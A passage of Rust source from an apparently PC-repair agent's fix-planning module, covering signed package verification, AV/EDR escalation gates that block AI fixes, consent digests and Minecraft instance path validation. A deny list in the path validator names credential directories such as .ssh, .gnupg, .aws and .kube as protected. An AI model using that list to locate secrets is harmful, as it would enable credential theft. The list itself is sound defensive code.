pub fn build_diagnose_response_with_signature_packs(
  id: serde_json::Value,
  diagnostic_id: String,
  system_state: &crate::SystemState,
  mut problems: Vec<serde_json::Value>,
  sig_ctx: SignatureEvalContext<'_>,
  extra_indicators: &[String],
) -> JsonRpcResponse {
  let (sig_eval, signature_matches) = match sig_ctx.base_dir {
    Some(dir) => {
      let (eval, enriched) = crate::scanner::enrich_diagnose_with_signature_packs(
        &diagnostic_id,
        system_state,
        &mut problems,
        dir,
        sig_ctx.device_ring,
        sig_ctx.trusted_pubkeys_hex,
        extra_indicators,
      );
      (Some(eval), enriched)
    }
    None => (None, Vec::new()),
  };
  build_diagnose_response(
    id,
    diagnostic_id,
    problems,
    sig_eval.as_ref(),
    &signature_matches,
  )
}

/// Native scan — checks for real broken things.
/// Params: { "category": "crashes" | "browser" | "malware" | ... | null (= all) }
async fn handle_scan(params: Option<&serde_json::Value>, id: serde_json::Value) -> JsonRpcResponse {
  let category = params
    .and_then(|p| p.get("category"))
    .and_then(|v| v.as_str())
    .map(|s| crate::scanner::ScanCategory::from_str(s));

  let scan_result = tokio::task::spawn_blocking(move || {
    let mut result = crate::scanner::engine::ScanEngine::scan(category);
    let base_dir = dirs::home_dir().map(|h| h.join(".justfixit"));
    let (sig_eval, signature_matches) = match base_dir.as_deref() {
      Some(dir) => {
        let ring = crate::scanner::resolve_device_ring_fail_closed();
        let trusted_keys = crate::cache::resolve_all_trusted_jfx_keys();
        let (eval, enriched) = crate::scanner::enrich_scan_result_with_signature_packs(
          &mut result,
          dir,
          ring,
          &trusted_keys,
          &[],
        );
        (Some(eval), enriched)
      }
      None => (None, Vec::new()),
    };
    (result, sig_eval, signature_matches)
  })
  .await;

  match scan_result {
    Ok((result, sig_eval, signature_matches)) => {
      build_scan_response(id, result, sig_eval.as_ref(), &signature_matches)
    }
    Err(e) => JsonRpcResponse::error(id, INTERNAL_ERROR, format!("scan failed: {e}")),
  }
}

// ---------------------------------------------------------------------------
// Fix It: propose_fix / approve_and_execute_fix
// ---------------------------------------------------------------------------

/// JSON-RPC error code: the problem has no safe, tested fix. Nothing ran.
const NOT_ACTIONABLE: i32 = -32010;

const NO_FIX_REASON: &str = "We don't have a safe, tested fix for this yet. Nothing was changed.";
const AV_EDR_ESCALATION_REASON: &str = "This finding requires dedicated AV/EDR review or an approved security remediation package. Automated general or AI fixes are blocked for safety.";
const REJECTED_PACKAGE_REASON: &str = "The fix for this problem didn't pass our safety check, so we didn't offer it. Nothing was changed.";

/// Certified JFX package IDs explicitly allowed to run for findings tagged
/// `escalation: av_edr_required` (active malware or disabled security controls).
pub const AV_EDR_ALLOWED_PACKAGES: &[&str] = &[
  "com.microsoft.defender.repair",
  "com.justfixit.security.defender-deep-scan",
  "com.justfixit.security.firewall-and-smartscreen.restore",
  "com.justfixit.partner.malwarebytes.install-ready",
];

/// Returns `true` if `package_id` is in [`AV_EDR_ALLOWED_PACKAGES`].
pub fn is_av_edr_allowed_package(package_id: &str) -> bool {
  AV_EDR_ALLOWED_PACKAGES.contains(&package_id)
}
const PENDING_NOTE: &str = "This problem is measured over the last hour of system activity, so we'll check it again on the next scan.";
const ASYNC_REBUILD_PENDING_NOTE: &str = "This repair runs asynchronously in the background and may take several minutes to complete, so we'll check it again on the next scan.";
const TOOL_INSTALL_PENDING_NOTE: &str = "Partner tool installation completed; run the installed tool to resolve the issue, and we'll re-check on the next scan.";
const STILL_DETECTED_NOTE: &str = "The problem was still detected after the fix.";
const RESOLVED_NOTE: &str = "A new scan no longer finds this problem.";
const NOT_RECHECKED_NOTE: &str =
  "We couldn't re-check this right now. It will be checked again on the next scan.";

/// Package ID prefix reserved for partner tool installer/helper integrations.
const PARTNER_PACKAGE_PREFIX: &str = "com.justfixit.partner.";

/// The problem a Fix It request is about, as the UI forwards it from the scan.
///
/// Params: `problem_id` (required), `title`, `description`, `category`,
/// `evidence` (string[]), `fix_package_id` (string|null). Missing fields keep
/// their pre-0.1.5 defaults so an older shell still gets an answer.
#[derive(Debug, Clone)]
pub struct ProblemParams {
  pub problem_id: String,
  pub title: String,
  pub description: String,
  pub category: String,
  pub evidence: Vec<String>,
  pub fix_package_id: Option<String>,
}

impl ProblemParams {
  pub fn from_params(params: Option<&serde_json::Value>) -> Option<Self> {
    let text = |key: &str| {
      params
        .and_then(|p| p.get(key))
        .and_then(|v| v.as_str())
        .map(String::from)
    };
    let problem_id = text("problem_id")?;
    let title = text("title").unwrap_or_else(|| "Unknown issue".to_string());
    let description = text("description").unwrap_or_default();
    let evidence = params
      .and_then(|p| p.get("evidence"))
      .and_then(|v| v.as_array())
      .map(|arr| {
        arr
          .iter()
          .filter_map(|v| v.as_str().map(String::from))
          .collect()
      })
      .unwrap_or_else(|| {
        if description.is_empty() {
          vec![title.clone()]
        } else {
          vec![description.clone()]
        }
      });
    Some(Self {
      problem_id,
      category: text("category").unwrap_or_else(|| "other".to_string()),
      fix_package_id: text("fix_package_id").filter(|id| !id.trim().is_empty()),
      title,
      description,
      evidence,
    })
  }

  fn issue(&self) -> crate::scanner::engine::Issue {
    crate::scanner::engine::Issue {
      id: self.problem_id.clone(),
      title: self.title.clone(),
      description: self.description.clone(),
      severity: 1,
      category: self.category.clone(),
      fix_package_id: self.fix_package_id.clone(),
      evidence: self.evidence.clone(),
      local_details: Vec::new(),
    }
  }
}

/// What Fix It will do for a problem.
#[derive(Debug, Clone)]
pub enum FixPlan {
  /// A certified package from the local cache; executed via the package path.
  Package {
    fix_package_id: String,
    /// SHA-256 hex digest of the exact cached `.jfx` bytes previewed at propose
    /// time, re-verified before execution to prevent propose->approve TOCTOU (#193).
    package_sha256: String,
    proposal: ai_fix::ProposedFix,
  },
  /// Steps proposed after a language model answered.
  Ai(ai_fix::ProposedFix),
  /// The built-in Minecraft repair (signed embedded/catalog packages run by
  /// the native engine, instance backed up first). Local only: needs no
  /// model, no cloud and no sign-in.
  Minecraft {
    instance_path: String,
    proposal: ai_fix::ProposedFix,
  },
  /// No safe, tested fix. Nothing may be executed.
  NotActionable { reason: String },
}

/// Everything the Fix It path depends on, so tests can supply their own.
pub struct FixContext<'a> {
  pub router: &'a crate::routing::DiagnosticRouter,
  pub cache: Option<&'a crate::cache::PackageCache>,
  /// Primary trusted Ed25519 public key (64-char hex) for catalog packages.
  pub trusted_key_hex: Option<&'a str>,
  /// Optional additional Ed25519 rotation public keys (64-char hex) loaded from
  /// the admin-owned system `CatalogPolicyConfig`.
  pub rotation_keys: &'a [String],
  /// Agent data dir holding the kill switch (`~/.justfixit`).
  pub base_dir: Option<&'a std::path::Path>,
  pub dry_run: bool,
  /// Issue ids a post-fix rescan of the given category finds. `None` runs
  /// the real scan engine.
  pub rescan: Option<&'a (dyn Fn(&str) -> Vec<String> + Sync)>,
  /// Finds a Minecraft instance for a Minecraft problem whose evidence names
  /// none. `None` turns the built-in Minecraft repair off (tests that don't
  /// exercise it).
  pub minecraft_instance: Option<&'a (dyn Fn() -> Option<String> + Sync)>,
  /// Optional local LLM provider for `AiFixLoop` when no certified JFX package
  /// matches and no cloud candidate plan is present (#204).
  pub ai_llm: Option<&'a dyn crate::jfx::ai_loop::AiLlmProvider>,
}

impl FixContext<'_> {
  /// Effective deduplicated list of trusted Ed25519 public keys (primary +
  /// rotation keys) for JFX package verification.
  pub fn effective_trusted_keys(&self) -> Vec<String> {
    crate::cache::collect_trusted_jfx_keys(self.trusted_key_hex, self.rotation_keys)
  }
}

/// A proposed fix plan cached between `propose_fix` and `approve_and_execute_fix`,
/// tagged with its canonical SHA-256 digest, server-computed backup recommendation,
/// and issuance time (#193).
#[derive(Debug, Clone)]
struct PendingFixPlan {
  plan: FixPlan,
  digest: String,
  backup_recommendation: crate::agent::snapshot::BackupRecommendation,
  issued_at: Instant,
}

impl FixPlan {
  /// Human-readable summary and risk level derived strictly from the approved
  /// server-side plan (never from caller-supplied approval parameters) (#193).
  fn audit_summary_and_risk(&self) -> (String, String) {
    let proposal = match self {
      FixPlan::Package { proposal, .. }
      | FixPlan::Ai(proposal)
      | FixPlan::Minecraft { proposal, .. } => Some(proposal),
      FixPlan::NotActionable { reason } => {
        return (reason.chars().take(200).collect(), "none".into());
      }
    };
    let Some(p) = proposal else {
      return (String::new(), "unknown".into());
    };
    (
      p.summary.chars().take(200).collect(),
      format!("{:?}", p.risk_level),
    )
  }

  /// Compute a canonical length-prefixed, domain-separated SHA-256 digest
  /// binding a consent token to the exact fix plan shown to the user (#193).
  fn digest(&self) -> String {
    use sha2::{Digest, Sha256};

    fn update_str(h: &mut Sha256, s: &str) {
      h.update((s.len() as u64).to_le_bytes());
      h.update(s.as_bytes());
    }

    fn hash_proposal(h: &mut Sha256, proposal: &ai_fix::ProposedFix) {
      update_str(h, &proposal.issue_id);
      update_str(h, &proposal.summary);
      update_str(h, &format!("{:?}", proposal.risk_level));
      h.update([u8::from(proposal.requires_admin)]);
      update_str(h, &proposal.source);
      h.update((proposal.steps.len() as u64).to_le_bytes());
      for step in &proposal.steps {
        update_str(h, &step.description);
        match step.command_preview {
          Some(ref preview) => {
            h.update([1u8]);
            update_str(h, preview);
          }
          None => h.update([0u8]),
        }
        h.update([u8::from(step.requires_admin)]);
        h.update((step.delete_paths.len() as u64).to_le_bytes());
        for p in &step.delete_paths {
          update_str(h, p);
        }
      }
      // Bind any attached Wire JFX 1.0 candidate package payload into the
      // consent digest using canonical sorted-key JSON so approval is
      // cryptographically tied to the exact ops that execute (#204).
      fn canonical_json_value(v: &serde_json::Value) -> serde_json::Value {
        match v {
          serde_json::Value::Object(map) => {
            let mut entries: Vec<(&String, &serde_json::Value)> = map.iter().collect();
            entries.sort_by(|a, b| a.0.cmp(b.0));
            let mut out = serde_json::Map::with_capacity(entries.len());
            for (k, val) in entries {
              out.insert(k.clone(), canonical_json_value(val));
            }
            serde_json::Value::Object(out)
          }
          serde_json::Value::Array(arr) => {
            serde_json::Value::Array(arr.iter().map(canonical_json_value).collect())
          }
          other => other.clone(),
        }
      }
      match proposal.jfx_package {
        Some(ref pkg) => {
          h.update([1u8]);
          update_str(h, &pkg.package_id);
          update_str(h, &pkg.version);
          update_str(h, &pkg.jfx_version);
          h.update([u8::from(proposal.execute_as_wire_jfx)]);
          let canonical = canonical_json_value(&pkg.raw);
          match serde_json::to_string(&canonical) {
            Ok(raw_str) => {
              h.update([1u8]);
              update_str(h, &raw_str);
            }
            Err(_) => {
              h.update([2u8]);
            }
          }
        }
        None => h.update([0u8]),
      }
    }

    let mut h = Sha256::new();
    match self {
      FixPlan::Package {
        fix_package_id,
        package_sha256,
        proposal,
      } => {
        update_str(&mut h, "package");
        update_str(&mut h, fix_package_id);
        update_str(&mut h, package_sha256);
        hash_proposal(&mut h, proposal);
      }
      FixPlan::Ai(proposal) => {
        update_str(&mut h, "ai");
        hash_proposal(&mut h, proposal);
      }
      FixPlan::Minecraft {
        instance_path,
        proposal,
      } => {
        update_str(&mut h, "minecraft");
        update_str(&mut h, instance_path);
        hash_proposal(&mut h, proposal);
      }
      FixPlan::NotActionable { reason } => {
        update_str(&mut h, "none");
        update_str(&mut h, reason);
      }
    }
    format!("{:x}", h.finalize())
  }
}

/// Fix plans the user was shown, so approval executes exactly that plan.
static PENDING_FIX_PLANS: std::sync::LazyLock<
  std::sync::Mutex<std::collections::HashMap<String, PendingFixPlan>>,
> = std::sync::LazyLock::new(|| std::sync::Mutex::new(std::collections::HashMap::new()));

/// Decide what Fix It can do. Order: the problem's own certified package (if
/// cached and verified), else — for a Minecraft problem — the built-in
/// Minecraft repair when the instance has issues it can fix, else the AI path
/// when a real model answers, else nothing. There is no keyword/catch-all
/// fallback.
///
/// For findings carrying `escalation: av_edr_required`, `FixPlan::Ai` and
/// `FixPlan::Minecraft` are unconditionally blocked and certified packages are
/// restricted strictly to [`AV_EDR_ALLOWED_PACKAGES`].
///
/// The Minecraft step comes before the AI path because it is deterministic
/// and local: a signed-out machine with no usable model (local LLM timing out,
/// cloud skipped without credentials — Windows GUI QA #2914063044/#2914537647)
/// still gets Fix It, and nobody waits 60 s for a model first.
pub async fn resolve_fix_plan(problem: &ProblemParams, ctx: &FixContext<'_>) -> FixPlan {
  use crate::agent::fix_flow::{self, FixFlowError};
  use crate::routing::RouteStrategy;
  use crate::scanner::checks::persistence_audit::issue_requires_av_edr_escalation;

  let issue = problem.issue();
  let av_edr_required = issue_requires_av_edr_escalation(&issue);
  let trusted_keys = ctx.effective_trusted_keys();
  let load_package_plan =
    |fix_package_id: &str, cache: &crate::cache::PackageCache| -> Result<FixPlan, FixFlowError> {
      let (verified, package_sha256) = fix_flow::load_cached_verified_package_with_keys_and_hash(
        cache,
        fix_package_id,
        &trusted_keys,
      )?;
      info!(
        problem_id = %problem.problem_id,
        jfx_package = %fix_package_id,
        "fix plan: certified package from cache"
      );
      Ok(FixPlan::Package {
        fix_package_id: fix_package_id.to_string(),
        package_sha256,
        proposal: ai_fix::proposal_from_verified_package(
          &problem.problem_id,
          fix_package_id,
          &verified,
        ),
      })
    };

  // 1. Direct scanner-supplied certified package ID (JFX-first).
  if let Some(fix_package_id) = &problem.fix_package_id {
    if av_edr_required && !is_av_edr_allowed_package(fix_package_id) {
      warn!(
        problem_id = %problem.problem_id,
        jfx_package = %fix_package_id,
        "fix package blocked by AV/EDR escalation gate"
      );
      return FixPlan::NotActionable {
        reason: AV_EDR_ESCALATION_REASON.to_string(),
      };
    }
    if let Some(cache) = ctx.cache {
      match load_package_plan(fix_package_id, cache) {
        Ok(plan) => return plan,
        Err(e @ (FixFlowError::SignatureRejected { .. } | FixFlowError::NoTrustedKey)) => {
          warn!(problem_id = %problem.problem_id, jfx_package = %fix_package_id, error = %e, "fix package rejected at trust boundary");
          return FixPlan::NotActionable {
            reason: REJECTED_PACKAGE_REASON.to_string(),
          };
        }
        Err(e) => {
          info!(problem_id = %problem.problem_id, jfx_package = %fix_package_id, error = %e, "fix package not usable from cache — falling back to index/AI");
        }
      }
    }
  }

  // 2. Built-in Minecraft native repair (deterministic, local, signed).
  //    Never run for AV/EDR-escalated findings.
  if !av_edr_required && let Some(plan) = minecraft_fix_plan(problem, ctx).await {
    return plan;
  }

  // 3. Route through DiagnosticRouter: Stage 0/1 local JFX index FIRST,
  //    escalating to local/cloud AI ONLY if no certified JFX module matches.
  if issue.evidence.is_empty() {
    return FixPlan::NotActionable {
      reason: NO_FIX_REASON.to_string(),
    };
  }
  let platform = if cfg!(target_os = "macos") {
    "macos"
  } else if cfg!(target_os = "windows") {
    "windows"
  } else {
    "linux"
  };

  let decision = match ctx.router.route(&issue.evidence, platform).await {
    Ok(d) => d,
    Err(e) => {
      info!(problem_id = %problem.problem_id, reason = %e, "fix plan: routing failed — nothing proposed");
      return FixPlan::NotActionable {
        reason: if av_edr_required {
          AV_EDR_ESCALATION_REASON.to_string()
        } else {
          NO_FIX_REASON.to_string()
        },
      };
    }
  };

  // 3a. JFX-first: if the local JFX index OR cloud escalation identified a
  //     certified package ID that is cached and signature-verified locally,
  //     use that certified package before falling back to AI plan synthesis (#204).
  if (decision.source == "jfx-index"
    || decision.strategy == RouteStrategy::SignatureMatch
    || decision.strategy == RouteStrategy::CloudEscalation)
    && let Some(ref matched_id) = decision.fix_package_id
  {
    if av_edr_required && !is_av_edr_allowed_package(matched_id) {
      warn!(
        problem_id = %problem.problem_id,
        jfx_package = %matched_id,
        "routed fix package blocked by AV/EDR escalation gate"
      );
      return FixPlan::NotActionable {
        reason: AV_EDR_ESCALATION_REASON.to_string(),
      };
    }
    if let Some(cache) = ctx.cache {
      match load_package_plan(matched_id, cache) {
        Ok(plan) => return plan,
        Err(e @ (FixFlowError::SignatureRejected { .. } | FixFlowError::NoTrustedKey)) => {
          warn!(problem_id = %problem.problem_id, jfx_package = %matched_id, error = %e, "indexed/cloud fix package rejected at trust boundary");
          return FixPlan::NotActionable {
            reason: REJECTED_PACKAGE_REASON.to_string(),
          };
        }
        Err(e) => {
          info!(problem_id = %problem.problem_id, jfx_package = %matched_id, error = %e, "matched fix package missing or unusable in local cache — continuing to AI fallback");
        }
      }
    }
  }

  // 3b. Block AI-synthesized fixes whenever AV/EDR escalation applies.
  if av_edr_required {
    info!(
      problem_id = %problem.problem_id,
      "fix plan: AI fallback blocked by AV/EDR escalation gate"
    );
    return FixPlan::NotActionable {
      reason: AV_EDR_ESCALATION_REASON.to_string(),
    };
  }

  // 3c. No local certified JFX module matched: fall back to AI proposal
  //     (cloud Wire JFX candidate plan -> local AiFixLoop -> evidence fallback).
  let generator = crate::jfx::generator::JfxGenerator::new(Default::default());
  let tier = crate::hardware::detect_profile().tier;
  match ai_fix::propose_ai_fix_from_decision(&issue, decision, &generator, tier, ctx.ai_llm).await {
    Ok(proposal) => FixPlan::Ai(proposal),
    Err(e) => {
      info!(problem_id = %problem.problem_id, reason = %e, "fix plan: no safe fix — nothing proposed");
      FixPlan::NotActionable {
        reason: NO_FIX_REASON.to_string(),
      }
    }
  }
}

/// A problem the built-in Minecraft repair is for: the Minecraft category,
/// Minecraft's own scan ids, or the app-log scanner's Minecraft entries
/// (`applog-minecraft-fatal` / `-errors`).
pub fn is_minecraft_problem(problem: &ProblemParams) -> bool {
  problem.category.eq_ignore_ascii_case("minecraft")
    || problem.problem_id.starts_with("minecraft-")
    || problem.problem_id.starts_with("applog-minecraft-")
}

/// Validate that an explicit or evidence-derived Minecraft `instance_path` is an
/// absolute, non-traversal, non-symlink Minecraft instance directory strictly
/// inside the current user's home directory (excluding `$HOME` itself and
/// sensitive home dot-directories like `.ssh` / `.justfixit`) (#193).
fn validate_minecraft_instance_path(raw: &str) -> Result<String, String> {
  validate_minecraft_instance_path_in(raw, dirs::home_dir().as_deref(), cfg!(test))
}

fn validate_minecraft_instance_path_in(
  raw: &str,
  home_root: Option<&std::path::Path>,
  allow_temp_root: bool,
) -> Result<String, String> {
  const DENIED_HOME_SUBDIRS: &[&str] = &[
    ".ssh",
    ".gnupg",
    ".aws",
    ".kube",
    ".justfixit",
    ".docker",
    ".npm",
    ".cargo",
    ".rustup",
    ".git",
  ];
  const INSTANCE_MARKERS: &[&str] = &[
    "mods",
    "saves",
    "versions",
    "options.txt",
    "launcher_profiles.json",
    "logs",
    "crash-reports",
    "config",
  ];

  let trimmed = raw.trim();
  if trimmed.is_empty() {
    return Err("instance_path must not be empty".to_string());
  }
  if trimmed.bytes().any(|b| b == 0 || b < 0x20 || b == 0x7f) {
    return Err("instance_path contains forbidden control characters".to_string());
  }
  let path = std::path::Path::new(trimmed);
  if !path.is_absolute() {
    return Err("instance_path must be an absolute path".to_string());
  }
  if path
    .components()
    .any(|c| matches!(c, std::path::Component::ParentDir))
  {
    return Err("instance_path must not contain '..' traversal segments".to_string());
  }
  let meta = std::fs::symlink_metadata(path)
    .map_err(|_| "instance_path does not exist or is unreadable".to_string())?;
  if meta.file_type().is_symlink() || !meta.file_type().is_dir() {
    return Err("instance_path must be a real directory (not a symlink)".to_string());
  }
  let canonical = std::fs::canonicalize(path)
    .map_err(|_| "instance_path could not be canonicalized".to_string())?;

  let mut allowed_roots: Vec<PathBuf> = Vec::new();
  let home_canon = home_root.and_then(|h| std::fs::canonicalize(h).ok());
  if let Some(ref c) = home_canon {
    allowed_roots.push(c.clone());
  }
  if allow_temp_root && let Ok(c) = std::fs::canonicalize(std::env::temp_dir()) {
    allowed_roots.push(c);
  }
  let matched_root = allowed_roots
    .iter()
    .find(|root| canonical.starts_with(root) && canonical != **root);
  let Some(root) = matched_root else {
    return Err(
      "instance_path must be a subdirectory strictly inside the user's home directory".to_string(),
    );
  };

  if let Some(ref home) = home_canon
    && root == home
    && let Ok(rel) = canonical.strip_prefix(home)
    && let Some(std::path::Component::Normal(first)) = rel.components().next()
  {
    let first_str = first.to_string_lossy();
    if DENIED_HOME_SUBDIRS
      .iter()
      .any(|d| first_str.eq_ignore_ascii_case(d))
    {
      return Err("instance_path points into a protected home subdirectory".to_string());
    }
  }

  let has_marker = INSTANCE_MARKERS.iter().any(|m| canonical.join(m).exists());
  if !has_marker {
    return Err("instance_path does not appear to be a Minecraft instance directory".to_string());
  }

  let display = canonical.display().to_string();
  #[cfg(windows)]
  let display = display
    .strip_prefix(r"\\?\")
    .unwrap_or(&display)
    .to_string();
  Ok(display)
}

/// The instance a Minecraft problem's evidence points at: the parent of the
/// `logs` / `crash-reports` directory holding the log, when that parent looks
/// like an instance (has `mods`, `saves`, `versions` or `options.txt`) and
/// passes [`validate_minecraft_instance_path`].
pub fn minecraft_instance_from_evidence(evidence: &[String]) -> Option<String> {
  minecraft_instance_from_evidence_with_root(evidence, dirs::home_dir().as_deref(), cfg!(test))
}

/// Like [`minecraft_instance_from_evidence`], validating home confinement
/// against an explicit `home_root` instead of `dirs::home_dir()`.
///
/// Allows integration tests to exercise strict home-confinement validation
/// inside an isolated temporary directory without touching the real `$HOME`.
pub fn minecraft_instance_from_evidence_in(
  evidence: &[String],
  home_root: &std::path::Path,
) -> Option<String> {
  minecraft_instance_from_evidence_with_root(evidence, Some(home_root), false)
}

fn minecraft_instance_from_evidence_with_root(
  evidence: &[String],
  home_root: Option<&std::path::Path>,
  allow_temp_root: bool,
) -> Option<String> {
  evidence.iter().find_map(|line| {
    let path = std::path::Path::new(line.trim());
    if !path.is_absolute() {
      return None;
    }
    let dir = path.ancestors().find(|a| {
      a.file_name()
        .and_then(|n| n.to_str())
        .is_some_and(|n| n.eq_ignore_ascii_case("logs") || n.eq_ignore_ascii_case("crash-reports"))
    })?;
    let instance = dir.parent()?;
    let looks_like_instance = ["mods", "saves", "versions", "options.txt"]
      .iter()
      .any(|m| instance.join(m).exists());
    if !looks_like_instance {
      return None;
    }
    validate_minecraft_instance_path_in(&instance.display().to_string(), home_root, allow_temp_root)
      .ok()
  })
}

/// Diagnose a Minecraft instance with the native engine (blocking task).
async fn diagnose_minecraft_instance(
  instance_path: String,
) -> Result<(justfixit_minecraft_core::DiagnosticReport, u64), String> {
  tokio::task::spawn_blocking(move || {
    use justfixit_minecraft_core::orchestrator::MinecraftDiagnostics;
    use justfixit_minecraft_native::{NativeArchiveReader, NativeFileSystem};
    let system_ram = total_memory_bytes();
    let report = MinecraftDiagnostics::diagnose(
      &instance_path,
      system_ram,
      &NativeFileSystem,
      &NativeArchiveReader,
    );
    (report, system_ram)
  })
  .await
  .map_err(|e| format!("minecraft diagnostic task failed: {e}"))
}

/// What the problem card shows for the built-in Minecraft repair.
pub fn minecraft_proposal(
  issue_id: &str,
  report: &justfixit_minecraft_core::DiagnosticReport,
) -> ai_fix::ProposedFix {
  let steps = report
    .issues
    .iter()
    .map(|issue| ai_fix::ProposedStep {
      description: issue.description.clone(),
      command_preview: Some("Built-in Minecraft repair".to_string()),
      requires_admin: false,
      delete_paths: vec![],
    })
    .collect();
  let n = report.issues.len();
  ai_fix::ProposedFix {
    issue_id: issue_id.to_string(),
    summary: format!(
      "Repair your Minecraft instance ({n} problem{} found).",
      if n == 1 { "" } else { "s" }
    ),
    steps,
    risk_level: ai_fix::RiskLevel::Low,
    requires_admin: false,
    diagnosis: format!("Built-in Minecraft repair for {}", report.instance_path),
    confidence: 1.0,
    source: "minecraft_native".to_string(),
    jfx_package: None,
    execute_as_wire_jfx: false,
  }
}

/// [`FixPlan::Minecraft`] for a Minecraft problem whose instance has issues
/// the native engine finds; `None` otherwise (falls through to the AI path).
async fn minecraft_fix_plan(problem: &ProblemParams, ctx: &FixContext<'_>) -> Option<FixPlan> {
  let detect = ctx.minecraft_instance?;
  if !is_minecraft_problem(problem) {
    return None;
  }
  let Some(instance_path) = minecraft_instance_from_evidence(&problem.evidence).or_else(detect)
  else {
    info!(problem_id = %problem.problem_id, "fix plan: Minecraft problem but no instance found");
    return None;
  };
  let report = match diagnose_minecraft_instance(instance_path.clone()).await {
    Ok((report, _)) => report,
    Err(e) => {
      warn!(problem_id = %problem.problem_id, error = %e, "fix plan: Minecraft diagnosis failed");
      return None;
    }
  };
  if report.issues.is_empty() {
    info!(problem_id = %problem.problem_id, instance_path = %instance_path, "fix plan: Minecraft instance has no issues the built-in repair handles");
    return None;
  }
  info!(problem_id = %problem.problem_id, instance_path = %instance_path, issues = report.issues.len(), "fix plan: built-in Minecraft repair (local, no sign-in)");
  Some(FixPlan::Minecraft {
    proposal: minecraft_proposal(&problem.problem_id, &report),
    instance_path,
  })
}

fn remember_fix_plan(
  problem_id: &str,
  plan: &FixPlan,
  backup_recommendation: &crate::agent::snapshot::BackupRecommendation,
) -> String {
  let digest = plan.digest();
  if let Ok(mut plans) = PENDING_FIX_PLANS.lock() {
    let now = Instant::now();
    plans.retain(|_, v| now.saturating_duration_since(v.issued_at) <= CONSENT_TOKEN_TTL);
    if !plans.contains_key(problem_id)
      && plans.len() >= MAX_PENDING_FIX_PLANS
      && let Some(oldest) = plans
        .iter()
        .min_by_key(|(_, v)| v.issued_at)
        .map(|(k, _)| k.clone())
    {
      plans.remove(&oldest);
    }
    plans.insert(
      problem_id.to_string(),
      PendingFixPlan {
        plan: plan.clone(),
        digest: digest.clone(),
        backup_recommendation: backup_recommendation.clone(),
        issued_at: now,
      },
    );
  }
  digest
}

/// Parse an optional caller-supplied `backup_scope` JSON-RPC parameter strictly.
///
/// Returns `Ok(None)` when absent or `null`, `Ok(Some(scope))` for one of the
/// three canonical `snake_case` scope strings, and `Err(msg)` fail-closed for
/// any unrecognized string or non-string JSON value.
fn parse_optional_backup_scope(
  params: Option<&serde_json::Value>,
) -> Result<Option<crate::agent::snapshot::BackupScope>, String> {
  match params.and_then(|p| p.get("backup_scope")) {
    None | Some(serde_json::Value::Null) => Ok(None),
    Some(serde_json::Value::String(raw)) => {
      crate::agent::snapshot::BackupScope::parse_strict(raw).map(Some)
    }
    Some(_) => Err(
      "backup_scope must be a string ('targeted_files', 'full_machine', or 'skip_malware_safe')"
        .to_string(),
    ),
  }
}

/// Compute the deterministic [`crate::agent::snapshot::BackupRecommendation`]
/// for a resolved [`FixPlan`].
///
/// Security invariant: When the plan carries a signature-verified
/// `LoadedPackage` (`proposal.jfx_package`), its own signed `metadata`
/// (`category`, `package_id`, `name`/`title`, `description`, `tags`,
/// `requires_admin`, `risk_level`) is ALWAYS unioned with the caller-supplied
/// `problem` fields so misleading caller metadata (e.g., `category: "other"`,
/// `title: "Slow PC"`) can never downgrade a signed security/malware package
/// away from `SkipMalwareSafe`.
fn recommend_backup_for_plan(
  problem: &ProblemParams,
  plan: &FixPlan,
) -> crate::agent::snapshot::BackupRecommendation {
  match plan {
    FixPlan::Package {
      fix_package_id,
      proposal,
      ..
    } => {
      let extra_summary = if problem.description.is_empty() {
        proposal.summary.clone()
      } else {
        format!("{} {}", problem.description, proposal.summary)
      };
      let high_risk = matches!(proposal.risk_level, ai_fix::RiskLevel::High);
      if let Some(loaded) = proposal.jfx_package.as_ref() {
        crate::agent::snapshot::recommend_backup_scope_for_loaded_package(
          loaded,
          &problem.category,
          &problem.title,
          &extra_summary,
          proposal.requires_admin,
          high_risk,
        )
      } else {
        crate::agent::snapshot::recommend_backup_scope(
          &problem.category,
          Some(fix_package_id.as_str()),
          &problem.title,
          &format!("{extra_summary} {}", proposal.diagnosis),
          proposal.requires_admin,
          high_risk,
        )
      }
    }
    FixPlan::Ai(proposal) => {
      let extra_summary = if problem.description.is_empty() {
        proposal.summary.clone()
      } else {
        format!("{} {}", problem.description, proposal.summary)
      };
      let high_risk = matches!(proposal.risk_level, ai_fix::RiskLevel::High);
      if let Some(loaded) = proposal.jfx_package.as_ref() {
        crate::agent::snapshot::recommend_backup_scope_for_loaded_package(
          loaded,
          &problem.category,
          &problem.title,
          &extra_summary,
          proposal.requires_admin,
          high_risk,
        )
      } else {
        crate::agent::snapshot::recommend_backup_scope(
          &problem.category,
          problem.fix_package_id.as_deref(),
          &problem.title,
          &extra_summary,
          proposal.requires_admin,
          high_risk,
        )
      }
    }
    FixPlan::Minecraft { proposal, .. } => crate::agent::snapshot::recommend_backup_scope(
      &problem.category,
      Some("minecraft_native"),
      &problem.title,
      &proposal.summary,
      false,
      false,
    ),
    FixPlan::NotActionable { reason } => crate::agent::snapshot::recommend_backup_scope(
      &problem.category,
      problem.fix_package_id.as_deref(),
      &problem.title,
      reason,
      false,
      false,
    ),
  }
}

/// Like [`recommend_backup_for_plan`], additionally inspecting the verified
/// cached package from `ctx` when a `FixPlan::Package` (or `problem.fix_package_id`)
/// lacks an in-memory `LoadedPackage` (e.g., legacy packages).
fn recommend_backup_for_plan_with_ctx(
  problem: &ProblemParams,
  plan: &FixPlan,
  ctx: &FixContext<'_>,
) -> crate::agent::snapshot::BackupRecommendation {
  if let FixPlan::Package {
    fix_package_id,
    proposal,
    ..
  } = plan
    && proposal.jfx_package.is_none()
    && let (Some(cache), Some(trusted_key)) = (ctx.cache, ctx.trusted_key_hex)
    && let Ok(verified) =
      crate::agent::fix_flow::load_cached_verified_package(cache, fix_package_id, trusted_key)
  {
    let extra_summary = if problem.description.is_empty() {
      proposal.summary.clone()
    } else {
      format!("{} {}", problem.description, proposal.summary)
    };
    return crate::agent::snapshot::recommend_backup_scope_for_verified_package(
      &verified,
      &problem.category,
      &problem.title,
      &extra_summary,
      proposal.requires_admin,
      matches!(proposal.risk_level, ai_fix::RiskLevel::High),
    );
  }
  recommend_backup_for_plan(problem, plan)
}

/// `propose_fix` core. Result fields: `issue_id`, `summary`, `steps`,
/// `risk_level`, `requires_admin`, `diagnosis`, `confidence`, `consent_token`,
/// `backup_recommendation`, `escalation` (`"av_edr_required"` | `null`), plus
/// `actionable` (bool), `no_fix_reason` (string|null), `source`
/// (`"jfx_package"` | `"ai"` | `"minecraft_native"` | `"none"`), and
/// `fix_package_id` (string|null).
pub async fn propose_fix_dispatch(
  problem: &ProblemParams,
  ctx: &FixContext<'_>,
